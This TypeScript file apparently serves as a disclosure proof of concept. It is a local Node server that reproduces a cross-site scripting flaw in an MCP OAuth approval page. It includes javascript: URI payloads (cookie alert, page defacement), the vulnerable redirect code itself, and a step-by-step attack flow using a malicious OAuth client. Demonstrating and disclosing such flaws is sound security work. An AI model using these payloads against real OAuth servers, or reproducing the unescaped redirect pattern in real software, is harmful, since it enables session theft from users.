/**
 * XSS Proof of Concept - Standalone Node HTTP Server
 *
 * This PoC demonstrates the XSS vulnerability in the OAuth completion flow
 * found in:
 *   - demos/remote-mcp-server/src/utils.ts:354
 *   - demos/remote-mcp-server-autorag/src/utils.ts:354
 *   - demos/mcp-server-bearer-auth/src/utils.ts:354
 *
 * The vulnerability: `renderApproveContent()` places `redirectUrl` into a
 * <script data-redirect-url="${redirectUrl}"> attribute, then reads it back
 * via `script.dataset.redirectUrl` and assigns it to `window.location.href`.
 *
 * A `javascript:` URI contains NO HTML special characters, so Hono's html
 * tagged template escaping does nothing. The `dataset.redirectUrl` API returns
 * the raw unescaped attribute value, which is then executed by the browser
 * when assigned to `window.location.href`.
 *
 * Run: node xss-poc/poc-server.ts
 * Then open: http://localhost:3333
 */

import http from "node:http";
import url from "node:url";

const PORT = 3333;

// ─── Exact copy of the vulnerable rendering from utils.ts:324-362 ───
// (Stripped of Hono's html`` tag — the point is that the tag does NOT escape
//  javascript: URIs, so raw string interpolation is equivalent.)
function renderApproveContent(
	message: string,
	status: string,
	redirectUrl: string,
): string {
	const iconClass =
		status === "success"
			? "bg-green-100 text-green-800"
			: "bg-red-100 text-red-800";
	const icon = status === "success" ? "✓" : "✗";

	return `
		<div class="max-w-md mx-auto bg-white p-8 rounded-lg shadow-md text-center">
			<div class="mb-4">
				<span class="inline-block p-3 ${iconClass} rounded-full">${icon}</span>
			</div>
			<h1 class="text-2xl font-heading font-bold mb-4 text-gray-900">${message}</h1>
			<p class="mb-8 text-gray-600">
				You will be redirected back to the application shortly.
			</p>
			<a href="/" class="inline-block py-2 px-4 bg-primary text-white rounded-md font-medium hover:bg-primary/90 transition-colors">
				Return to Home
			</a>
			<script data-redirect-url="${redirectUrl}">
				setTimeout(() => {
					const script = document.querySelector('script[data-redirect-url]')
					window.location.href = script.dataset.redirectUrl;
				}, 2000);
			</script>
		</div>`;
}

// ─── Landing page HTML ───
function landingPage(): string {
	return `<!DOCTYPE html>
<html>
<head>
	<title>XSS PoC - OAuth Redirect Vulnerability</title>
	<style>
		body { font-family: system-ui; max-width: 800px; margin: 40px auto; padding: 0 20px; background: #f5f5f5; }
		h1 { color: #d32f2f; }
		.card { background: white; border-radius: 8px; padding: 24px; margin: 16px 0; box-shadow: 0 2px 4px rgba(0,0,0,0.1); }
		code { background: #f0f0f0; padding: 2px 6px; border-radius: 4px; font-size: 14px; }
		pre { background: #1e1e1e; color: #d4d4d4; padding: 16px; border-radius: 8px; overflow-x: auto; }
		a.btn { display: inline-block; padding: 12px 24px; background: #d32f2f; color: white; text-decoration: none; border-radius: 6px; margin: 8px 4px; font-weight: 600; }
		a.btn:hover { background: #b71c1c; }
		a.btn.safe { background: #388e3c; }
		a.btn.safe:hover { background: #2e7d32; }
		.warning { background: #fff3e0; border-left: 4px solid #ff9800; padding: 12px 16px; margin: 16px 0; border-radius: 0 8px 8px 0; }
	</style>
</head>
<body>
	<h1>XSS via Open Redirect in OAuth Completion Flow</h1>

	<div class="card">
		<h2>Vulnerability Summary</h2>
		<p>The <code>renderApproveContent()</code> function in <code>utils.ts:354</code> places a
		<code>redirectUrl</code> into a <code>&lt;script data-redirect-url="..."&gt;</code> attribute,
		then assigns it to <code>window.location.href</code> after 2 seconds.</p>
		<p>A <code>javascript:</code> URI contains <strong>no HTML special characters</strong>
		(<code>&lt; &gt; &amp; " '</code>), so Hono's template escaping does nothing.
		The browser's <code>dataset</code> API returns the raw value, which executes as JavaScript.</p>
	</div>

	<div class="card">
		<h2>Trigger the XSS</h2>
		<p>Click any button below. Each simulates the OAuth completion page with a malicious <code>redirectUrl</code>:</p>

		<h3>PoC 1: <code>javascript:alert(document.cookie)</code></h3>
		<a class="btn" href="/approve?redirect=javascript:alert(document.cookie)">
			Trigger XSS (alert cookie)
		</a>

		<h3>PoC 2: <code>javascript:alert('XSS')</code></h3>
		<a class="btn" href="/approve?redirect=javascript:alert('XSS')">
			Trigger XSS (alert box)
		</a>

		<h3>PoC 3: <code>javascript:document.body.innerHTML='...'</code></h3>
		<a class="btn" href="/approve?redirect=javascript:document.body.innerHTML='<h1>Page Defaced - XSS Executed</h1><p>An attacker could steal tokens, cookies, or phish credentials here.</p>'">
			Trigger XSS (DOM replacement)
		</a>

		<h3>Safe redirect (for comparison):</h3>
		<a class="btn safe" href="/approve?redirect=https://example.com">
			Safe redirect (https://example.com)
		</a>
	</div>

	<div class="warning">
		<strong>Note:</strong> The XSS triggers after a 2-second delay (matching the original code's <code>setTimeout</code>).
		Watch for the alert dialog or page change.
	</div>

	<div class="card">
		<h2>Vulnerable Code (from utils.ts:354-358)</h2>
		<pre>&lt;script data-redirect-url="\${redirectUrl}"&gt;
    setTimeout(() =&gt; {
        const script = document.querySelector('script[data-redirect-url]')
        window.location.href = script.dataset.redirectUrl;
    }, 2000);
&lt;/script&gt;</pre>
	</div>

	<div class="card">
		<h2>Attack Flow in Production</h2>
		<ol>
			<li>Attacker registers a malicious OAuth client with <code>redirect_uri: "javascript:alert(document.cookie)"</code></li>
			<li>Attacker crafts an OAuth authorization URL pointing to the MCP server</li>
			<li>Victim clicks the link and approves the authorization</li>
			<li><code>completeAuthorization()</code> returns <code>redirectTo</code> = the malicious URI</li>
			<li><code>renderAuthorizationApprovedContent(redirectTo)</code> embeds it into HTML</li>
			<li>After 2s, <code>window.location.href = "javascript:alert(document.cookie)"</code> executes</li>
		</ol>
	</div>
</body>
</html>`;
}

// ─── Approve page HTML (simulates the vulnerable OAuth approval endpoint) ───
function approvePage(redirectUrl: string): string {
	const content = renderApproveContent("Authorization approved!", "success", redirectUrl);
	return `<!DOCTYPE html>
<html>
<head>
	<title>MCP Remote Auth Demo - Authorization Status</title>
	<style>
		body { font-family: system-ui; max-width: 800px; margin: 40px auto; padding: 0 20px; background: #f5f5f5; }
		.debug { background: #1e1e1e; color: #d4d4d4; padding: 16px; border-radius: 8px; margin-top: 24px; font-family: monospace; font-size: 13px; }
		.debug strong { color: #ff6b6b; }
	</style>
</head>
<body>
	${content}

	<div class="debug">
		<strong>DEBUG INFO:</strong><br/>
		<br/>redirectUrl passed to renderApproveContent(): <strong>${redirectUrl}</strong>
		<br/>
		<br/>The script tag's data-redirect-url attribute contains this value verbatim.
		<br/>After 2 seconds, window.location.href will be set to this value.
		<br/>If it starts with "javascript:", the browser will execute the code.
	</div>
</body>
</html>`;
}

// ─── Node HTTP Server ───
const server = http.createServer((req, res) => {
	const parsed = url.parse(req.url || "/", true);
	const pathname = parsed.pathname || "/";

	res.setHeader("Content-Type", "text/html; charset=utf-8");

	if (pathname === "/approve") {
		const redirectUrl = (parsed.query.redirect as string) || "/";
		res.writeHead(200);
		res.end(approvePage(redirectUrl));
	} else {
		res.writeHead(200);
		res.end(landingPage());
	}
});

server.listen(PORT, () => {
	console.log("╔══════════════════════════════════════════════════════╗");
	console.log("║   XSS PoC Server - OAuth Redirect Vulnerability     ║");
	console.log("║                                                      ║");
	console.log("║   Open http://localhost:3333 in your browser          ║");
	console.log("║                                                      ║");
	console.log("║   Affected files:                                     ║");
	console.log("║   - demos/remote-mcp-server/src/utils.ts:354          ║");
	console.log("║   - demos/remote-mcp-server-autorag/src/utils.ts:354  ║");
	console.log("║   - demos/mcp-server-bearer-auth/src/utils.ts:354     ║");
	console.log("╚══════════════════════════════════════════════════════╝");
});
